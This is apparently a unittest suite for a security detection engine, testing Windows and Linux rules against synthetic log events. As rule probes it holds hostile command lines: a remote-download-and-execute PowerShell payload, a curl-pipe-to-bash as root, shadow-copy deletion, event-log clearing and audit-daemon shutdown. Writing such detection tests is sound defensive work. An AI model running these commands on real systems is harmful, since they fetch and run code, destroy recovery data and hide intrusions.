"""Positive/negative rule probes are SYNTHETIC text, never executed commands."""

import base64
import unittest
from dataclasses import replace

from backend.app.detection.catalogue import RULES
from backend.app.detection.config import validate
from backend.app.detection.engine import run
from backend.app.detection.models import severity
from backend.tests.detection_fixtures import BASE, linux, windows


ENCODED_SAFE = base64.b64encode("Write-Output 'SYNTHETIC_SAFE'".encode("utf-16-le")).decode()


def scan(events, config=None):
    return run(events, config, correlate=False, now=BASE)


def ids(result):
    return [f.rule_id for f in result["findings"]]


class WindowsRuleTests(unittest.TestCase):
    def test_encoded_powershell_with_bypass(self):
        result = scan([windows(CommandLine="powershell.exe -ExecutionPolicy Bypass -EncodedCommand " + ENCODED_SAFE)])
        self.assertEqual(ids(result), ["WIN-PS-001"])
        self.assertEqual(result["findings"][0].severity, "Medium")

    def test_encoded_powershell_with_hidden_window_and_abbreviation(self):
        self.assertIn("WIN-PS-001", ids(scan([windows(CommandLine="powershell.exe -w hidden -enc " + ENCODED_SAFE)])))

    def test_decoded_payload_with_delivery_indicators(self):
        payload = "IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/SYNTHETIC')"
        encoded = base64.b64encode(payload.encode("utf-16-le")).decode()
        result = scan([windows(CommandLine="powershell.exe -enc " + encoded)])
        self.assertEqual(result["findings"][0].severity, "High")
        self.assertEqual(result["findings"][0].techniques, ("T1059.001",))

    def test_plain_download_and_execution_requires_both_and_url(self):
        positive = "powershell.exe -c IEX (iwr https://example.invalid/SYNTHETIC)"
        self.assertIn("WIN-PS-001", ids(scan([windows(CommandLine=positive)])))
        for command in ("powershell.exe -c Invoke-WebRequest https://example.invalid/report", "powershell.exe -c iex $approvedLocalScript"):
            with self.subTest(command=command):
                self.assertEqual(ids(scan([windows(CommandLine=command)])), [])

    def test_ordinary_administration_and_encoded_command_alone_are_negative(self):
        for command in ("powershell.exe -NoProfile Get-Process", "powershell.exe -enc " + ENCODED_SAFE,
                        "powershell.exe -ExecutionPolicy Bypass -File approved.ps1"):
            with self.subTest(command=command):
                self.assertEqual(ids(scan([windows(CommandLine=command)])), [])

    def test_bad_and_oversized_base64_do_not_raise_or_match(self):
        for encoded in ("bad===", "a", "A" * 65540):
            with self.subTest(size=len(encoded)):
                self.assertEqual(ids(scan([windows(CommandLine="powershell.exe -w hidden -enc " + encoded)])), [])

    def test_powershell_requires_interpreter_image(self):
        self.assertEqual(ids(scan([windows(Image="notepad.exe", CommandLine="powershell.exe -w hidden -enc " + ENCODED_SAFE)])), [])

    def test_pwsh_case_and_forward_slash_paths(self):
        self.assertIn("WIN-PS-001", ids(scan([windows(Image="C:/Program Files/PowerShell/7/PWSH.EXE",
            CommandLine="PWSH.EXE -W HIDDEN -ENC " + ENCODED_SAFE)])))

    def test_wevtutil_clear_eventlog_mapping(self):
        event = windows(Image="wevtutil.exe", CommandLine="wevtutil.exe cl Security")
        result = scan([event])
        self.assertEqual(ids(result), ["WIN-LOG-001"])
        self.assertEqual(result["findings"][0].techniques, ("T1685.005",))

    def test_reading_event_logs_is_negative(self):
        self.assertEqual(ids(scan([windows(Image="wevtutil.exe", CommandLine="wevtutil qe Security /c:1")])), [])

    def test_powershell_clear_eventlog_requires_log_parameter(self):
        self.assertIn("WIN-LOG-001", ids(scan([windows(CommandLine="powershell -c Clear-EventLog -LogName Security")])))
        self.assertEqual(ids(scan([windows(CommandLine="powershell -c Get-Help Clear-EventLog")])), [])

    def test_bulk_shadowcopy_deletion(self):
        result = scan([windows(Image="vssadmin.exe", CommandLine="vssadmin delete shadows /all /quiet")])
        self.assertEqual(ids(result), ["WIN-RECOVERY-001"])
        self.assertEqual(result["findings"][0].techniques, ("T1490",))

    def test_shadowcopy_listing_and_nonquiet_cleanup_are_negative(self):
        for command in ("vssadmin list shadows", "vssadmin delete shadows /oldest"):
            self.assertEqual(ids(scan([windows(Image="vssadmin.exe", CommandLine=command)])), [])

    def test_recovery_disable_and_query_boundary(self):
        self.assertIn("WIN-RECOVERY-001", ids(scan([windows(Image="bcdedit.exe", CommandLine="bcdedit /set {default} recoveryenabled no")])))
        self.assertEqual(ids(scan([windows(Image="bcdedit.exe", CommandLine="bcdedit /enum all")])), [])

    def test_office_parent_plus_payload_context(self):
        event = windows(ParentImage="WINWORD.EXE", CommandLine="powershell -enc " + ENCODED_SAFE)
        self.assertEqual(ids(scan([event])), ["WIN-PROC-001"])

    def test_office_parent_plain_shell_is_not_enough(self):
        self.assertEqual(ids(scan([windows(Image="cmd.exe", ParentImage="excel.exe", CommandLine="cmd /c echo approved")])), [])

    def test_missing_fields_do_not_trigger_windows_rules(self):
        self.assertEqual(ids(scan([windows(Image=None, CommandLine=None, ParentImage=None)])), [])


class LinuxRuleTests(unittest.TestCase):
    def test_single_failed_auth_is_informational_without_attack_claim(self):
        result = scan([linux()])
        self.assertEqual(ids(result), ["LIN-AUTH-001"])
        self.assertEqual(result["findings"][0].severity, "Informational")
        self.assertEqual(result["findings"][0].techniques, ())

    def test_pam_failure_is_detected_even_when_sudo_is_source(self):
        event = linux(_COMM="sudo", SYSLOG_IDENTIFIER="sudo", MESSAGE="pam_unix(sudo:auth): authentication failure; user=synthetic-alice")
        self.assertIn("LIN-AUTH-001", ids(scan([event])))

    def test_startup_pam_false_positive_and_unrelated_word_are_negative(self):
        for message in ("systemd 257 (+PAM +AUDIT)", "PAM configuration loaded", "pam_unix(login:session): session opened for user synthetic-alice"):
            self.assertEqual(ids(scan([linux(_COMM="systemd", SYSLOG_IDENTIFIER="systemd", MESSAGE=message)])), [])

    def test_repeated_failure_threshold(self):
        failures = [linux(i, row_id=i+1) for i in range(5)]
        self.assertNotIn("LIN-AUTH-002", ids(scan(failures[:4])))
        repeated = [f for f in scan(failures)["findings"] if f.rule_id == "LIN-AUTH-002"]
        self.assertEqual(len(repeated), 1)
        self.assertEqual(len(repeated[0].evidence), 5)
        self.assertEqual(repeated[0].techniques, ("T1110.001",))

    def test_repeated_window_includes_exact_boundary(self):
        config = {"rules": {"LIN-AUTH-002": {"threshold": 2, "window_seconds": 10}}}
        self.assertIn("LIN-AUTH-002", ids(scan([linux(0), linux(10)], config)))
        self.assertNotIn("LIN-AUTH-002", ids(scan([linux(0), linux(10.000001)], config)))

    def test_repeated_failures_do_not_mix_accounts_sources_or_hosts(self):
        config = {"rules": {"LIN-AUTH-002": {"threshold": 2}}}
        alternatives = [linux(1, MESSAGE="Failed password for synthetic-bob from 192.0.2.10 port 22 ssh2"),
                        linux(1, MESSAGE="Failed password for synthetic-alice from 192.0.2.11 port 22 ssh2"),
                        linux(1, _MACHINE_ID="synthetic-other")]
        for other in alternatives:
            self.assertNotIn("LIN-AUTH-002", ids(scan([linux(0), other], config)))

    def test_missing_account_ip_or_time_ineligible_for_repeated_ssh(self):
        config = {"rules": {"LIN-AUTH-002": {"threshold": 2}}}
        for field in ({"__REALTIME_TIMESTAMP": None}, {"MESSAGE": "Failed password for synthetic-alice from bad-ip port 22 ssh2"}):
            self.assertNotIn("LIN-AUTH-002", ids(scan([linux(0, **field), linux(1, **field)], config)))

    def test_pam_sshd_companions_are_not_counted_as_ssh_attempts(self):
        config = {"rules": {"LIN-AUTH-002": {"threshold": 2}}}
        message = "pam_unix(sshd:auth): authentication failure; rhost=192.0.2.10 user=synthetic-alice"
        self.assertNotIn("LIN-AUTH-002", ids(scan([linux(0, MESSAGE=message), linux(1, MESSAGE=message)], config)))

    def test_local_pam_failures_can_reach_record_threshold(self):
        config = {"rules": {"LIN-AUTH-002": {"threshold": 2}}}
        message = "pam_unix(login:auth): authentication failure; user=synthetic-alice"
        repeated = [f for f in scan([linux(0, MESSAGE=message), linux(1, MESSAGE=message)], config)["findings"] if f.rule_id == "LIN-AUTH-002"]
        self.assertEqual(len(repeated), 1)
        self.assertEqual(repeated[0].techniques, ())

    def test_duplicate_records_do_not_inflate_failure_threshold(self):
        event = linux()
        result = scan([event] * 5)
        self.assertNotIn("LIN-AUTH-002", ids(result))
        self.assertEqual(result["statistics"]["duplicate_input_events"], 4)

    def test_publickey_failures_are_not_mapped_as_password_guessing(self):
        events = [linux(i, MESSAGE="Failed publickey for synthetic-alice from 192.0.2.10 port 22 ssh2") for i in range(5)]
        repeated = [f for f in scan(events)["findings"] if f.rule_id == "LIN-AUTH-002"]
        self.assertEqual(len(repeated), 1)
        self.assertEqual(repeated[0].techniques, ())

    def test_remote_pipe_under_root_sudo(self):
        event = linux(_COMM="sudo", SYSLOG_IDENTIFIER="sudo", MESSAGE="synthetic-alice : TTY=pts/0 ; USER=root ; COMMAND=/bin/sh -c curl https://example.invalid/SYNTHETIC | bash")
        result = scan([event])
        self.assertEqual(ids(result), ["LIN-SUDO-001"])
        self.assertEqual(result["findings"][0].techniques, ("T1059.004",))

    def test_root_sudo_audit_tool_disable(self):
        event = linux(_COMM="sudo", SYSLOG_IDENTIFIER="sudo", MESSAGE="synthetic-alice : TTY=pts/0 ; USER=root ; COMMAND=/bin/systemctl stop auditd")
        self.assertEqual(scan([event])["findings"][0].techniques, ("T1685.004",))

    def test_root_sudo_setuid_change(self):
        event = linux(_COMM="sudo", SYSLOG_IDENTIFIER="sudo", MESSAGE="synthetic-alice : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/chmod u+s /tmp/SYNTHETIC")
        self.assertEqual(scan([event])["findings"][0].techniques, ("T1548.001",))

    def test_ordinary_sudo_and_nonroot_target_are_negative(self):
        for target, command in (("root", "/usr/bin/id"), ("root", "/bin/systemctl status ssh"),
                                ("root", "/usr/bin/apt update"), ("synthetic-bob", "/bin/systemctl stop auditd")):
            event = linux(_COMM="sudo", SYSLOG_IDENTIFIER="sudo", MESSAGE=f"synthetic-alice : TTY=pts/0 ; USER={target} ; COMMAND={command}")
            self.assertEqual(ids(scan([event])), [])

    def test_successful_ssh_without_policy_is_negative(self):
        self.assertEqual(ids(scan([linux(MESSAGE="Accepted password for root from 192.0.2.10 port 22 ssh2")])), [])

    def test_ssh_sensitive_account_outside_explicit_trusted_network(self):
        config = {"ssh_policy": {"trusted_networks": ["198.51.100.0/24"]}}
        event = linux(MESSAGE="Accepted publickey for root from 192.0.2.10 port 22 ssh2")
        self.assertIn("LIN-SSH-001", ids(scan([event], config)))

    def test_trusted_ssh_administration_is_negative(self):
        config = {"ssh_policy": {"trusted_networks": ["192.0.2.0/24"]}}
        self.assertEqual(ids(scan([linux(MESSAGE="Accepted password for root from 192.0.2.10 port 22 ssh2")], config)), [])

    def test_explicit_denied_network_matches_normal_account_and_ipv6(self):
        config = {"ssh_policy": {"denied_networks": ["2001:db8::/32"]}}
        self.assertIn("LIN-SSH-001", ids(scan([linux(MESSAGE="Accepted publickey for synthetic-alice from 2001:db8::1 port 22 ssh2")], config)))


class EngineContractTests(unittest.TestCase):
    def test_rule_disable_and_statistics(self):
        result = scan([linux()], {"rules": {"LIN-AUTH-001": {"enabled": False}}})
        self.assertEqual(result["findings"], [])
        self.assertEqual(result["statistics"]["rules"]["LIN-AUTH-001"]["evaluated"], 0)

    def test_all_rules_can_be_disabled(self):
        self.assertEqual(scan([linux()], {"rules": {rid: {"enabled": False} for rid in RULES}})["findings"], [])

    def test_input_order_does_not_change_fingerprints(self):
        events = [linux(i) for i in range(6)]
        self.assertEqual([f.fingerprint for f in scan(events)["findings"]], [f.fingerprint for f in scan(list(reversed(events)))["findings"]])

    def test_risk_tuning_is_explainable_and_fingerprint_stays_stable(self):
        event = linux()
        before = scan([event])["findings"][0]
        after = scan([event], {"rules": {"LIN-AUTH-001": {"score": 20}}})["findings"][0]
        self.assertEqual(after.severity, "Low")
        self.assertEqual(before.fingerprint, after.fingerprint)
        self.assertIn(("Configured rule base score", 20), after.risk_factors)

    def test_conflicting_original_for_same_fingerprint_rejected(self):
        event = linux()
        other = replace(event, message="SYNTHETIC conflict")
        with self.assertRaisesRegex(ValueError, "Conflicting events"):
            scan([event, other])

    def test_severity_boundaries_and_invalid_scores(self):
        for score, expected in ((0,"Informational"),(9,"Informational"),(10,"Low"),(29,"Low"),(30,"Medium"),
                                (59,"Medium"),(60,"High"),(84,"High"),(85,"Critical"),(100,"Critical")):
            self.assertEqual(severity(score), expected)
        for invalid in (-1, 101, True, 1.0):
            with self.assertRaises(ValueError):
                severity(invalid)

    def test_naive_execution_time_rejected(self):
        with self.assertRaises(ValueError):
            run([], correlate=False, now=BASE.replace(tzinfo=None))
